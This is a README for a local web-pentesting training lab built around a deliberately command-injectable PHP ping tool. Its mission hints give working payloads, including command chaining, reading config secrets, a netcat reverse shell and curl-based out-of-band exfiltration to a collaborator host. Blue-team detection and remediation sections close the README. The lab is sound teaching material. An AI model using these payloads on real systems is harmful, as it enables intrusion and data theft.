# Lab 01 — RCE / Command Injection

> **Course mapping:** *Web Pentesting Advanced — "Shells / Exploiting RCE"* (Johan Caluwé).
> Everything the lecture demonstrates is reproduced here as one realistic target:
> GET-based RCE, POST-based RCE, reverse shell (sub-shell of the web process),
> blind / out-of-band RCE, detection, and remediation.

---

## 🎬 Scenario

**NimbusNet** is a regional ISP. Its engineers use an internal **NOC Console** to
check whether hosts on the network are reachable. One of those tools shells out to
the system `ping` command and builds the command line by **gluing your input
straight onto it** — the textbook bug from the lecture:

```php
$output = shell_exec("ping -c 4 " . $_GET['host']);   // no sanitisation
```

You are a pentester with access to the console (it "sits behind the corporate
VPN", so there's no login). Your job: prove how far that one bug goes.

---

## 🧱 What's in the box

| Service | URL | Role |
|---|---|---|
| **web** — NimbusNet NOC Console | `http://127.0.0.1:8080` | The vulnerable target |
| **collaborator** — OOB listener | `http://127.0.0.1:9001` | Offline stand-in for interactsh / Burp Collaborator (for the blind lab) |

Vulnerable endpoints (each maps to a lecture slide):

| Page | Method | Lecture equivalent |
|---|---|---|
| `/diagnostics.php` | GET | `rce-GET.php` |
| `/tools.php` | POST | `rce-POST.php` |
| `/healthcheck.php` | POST | blind / out-of-band RCE (interactsh slide) |

---

## 🚀 Start the lab

**With Docker (recommended):**

```bash
cd labs/01-rce-command-injection
docker compose up --build
```

Open <http://127.0.0.1:8080>. Stop with `docker compose down`.
Reset to a clean state with `docker compose down && docker compose up --build --force-recreate`.

**Without Docker (host / WSL / VM):**

```bash
cd labs/01-rce-command-injection
./run-without-docker.sh          # prints where the flags live in this mode
# in another terminal, for the blind lab:
python3 collaborator/server.py
```

---

## 🛡️ Safety (please read once)

This app runs **real** OS commands from untrusted input — that is the entire point.
The lab is built to keep that contained:

- Every port is published on **`127.0.0.1` only** — nothing is exposed to your LAN.
- The vulnerable code runs **inside a throwaway container**, not on your host.
- No host folders are mounted into the target.

**Do not** put this on a VPS, a shared machine, a cloud box, or anything reachable
from the internet. Treat it like live malware: local, disposable, offline.

---

## 🎯 Missions

Work top to bottom — each builds on the last. Flags look like `AWPL{...}`.
Hints are collapsed; full solutions are in [`solution/WALKTHROUGH.md`](solution/WALKTHROUGH.md)
(spoilers — try first!).

### Mission 1 — Confirm GET-based RCE  →  `flag1`
Make the **Network Diagnostics** page run a command of your choice, then read the
file **`/var/www/flags/flag1_rce.txt`** (it lives outside the web root, so you can
only reach it by running commands on the box).

<details><summary>Hint</summary>

Separate commands with `;`. The lecture's first payload is literally `8.8.8.8; id`.
In a URL, encode the spaces/`;` or just type it into the form field.
</details>

### Mission 2 — Loot the source  →  `flag2`
The app's own configuration file is in the web root but you can't read PHP source
over HTTP (the server executes it). Read it off disk instead and recover the
hard-coded secret.

<details><summary>Hint</summary>

`...; cat /var/www/html/config.php`
</details>

### Mission 3 — Same bug, POST body  →  `flag3`
Repeat the attack on **Bulk Host Check** (`/tools.php`), which only reads `POST`.
Read **`/var/www/flags/flag3_post.txt`**. Use the form, `curl -d`, or a proxy.

<details><summary>Hint</summary>

```bash
curl -s http://127.0.0.1:8080/tools.php --data-urlencode 'host=8.8.8.8; cat /var/www/flags/flag3_post.txt'
```
</details>

### Mission 4 — Pop a reverse shell  →  `flag4`
A single command at a time is clumsy. Upgrade to an **interactive reverse shell**
(the lecture's "holy grail"), then read **`/opt/noc/flag4_revshell.txt`**. Notice
which user you become and why the shell feels "naked" (no prompt, no `$PATH`).

<details><summary>Hint</summary>

Listener on your host: `nc -lvp 1337`.
Payload (Docker): `...; nc host.docker.internal 1337 -e /bin/bash`.
Then in the caught shell: `python3 -c 'import pty;pty.spawn("/bin/bash")'` to upgrade it.
</details>

### Mission 5 — Blind RCE, out-of-band  →  `flag5`
**Service Monitor** (`/healthcheck.php`) never prints command output — only
Online/Offline. Prove execution anyway and **exfiltrate
`/var/www/flags/flag5_blind.txt`** to the collaborator.

<details><summary>Hint</summary>

Make the box call back to you and smuggle the data in the URL:
`...; curl http://collaborator:9001/?d=$(cat /var/www/flags/flag5_blind.txt | base64)`
then read `docker compose logs collaborator` and base64-decode (the lecture uses
CyberChef's *From Base64*).
</details>

---

## 🔵 Blue-team: detect what you just did

The lecture's defender half. From a shell on the target (or `docker compose exec web bash`):

```bash
tail -n20 /var/log/apache2/access.log      # the GET payload is sitting in the logs
ps afx                                      # see the attacker's live command tree...
netstat -n | grep ESTABLISHED              # ...and the reverse-shell socket (which ps misses once detached)
```

Questions to answer: *Why does `ps afx` show the GET/POST payload but not always
the reverse shell? Which artefact survives after the attacker disconnects?*

---

## 🟢 Remediation

A hardened drop-in replacement is in [`fixed/diagnostics.php`](fixed/diagnostics.php):
strict IP/hostname validation **+** `escapeshellarg()` **+** a fixed command template
(defense in depth). Try your Mission-1 payloads against it — they're rejected or
rendered inert.

To see it live, swap it in and reload:
```bash
docker compose exec web cp /var/www/html/../fixed/diagnostics.php /var/www/html/diagnostics.php   # if mounted
# or just read fixed/diagnostics.php and compare line-by-line with app/diagnostics.php
```

**Takeaways:** never build shell strings from user input; prefer APIs that don't
invoke a shell; validate against an allow-list; escaping is the last line, not the
first.

---

## ✅ Flag checklist

- [ ] `flag1` — GET RCE, file read outside web root
- [ ] `flag2` — read application source / hard-coded secret
- [ ] `flag3` — POST-based RCE
- [ ] `flag4` — interactive reverse shell as the web user
- [ ] `flag5` — blind RCE + out-of-band exfiltration
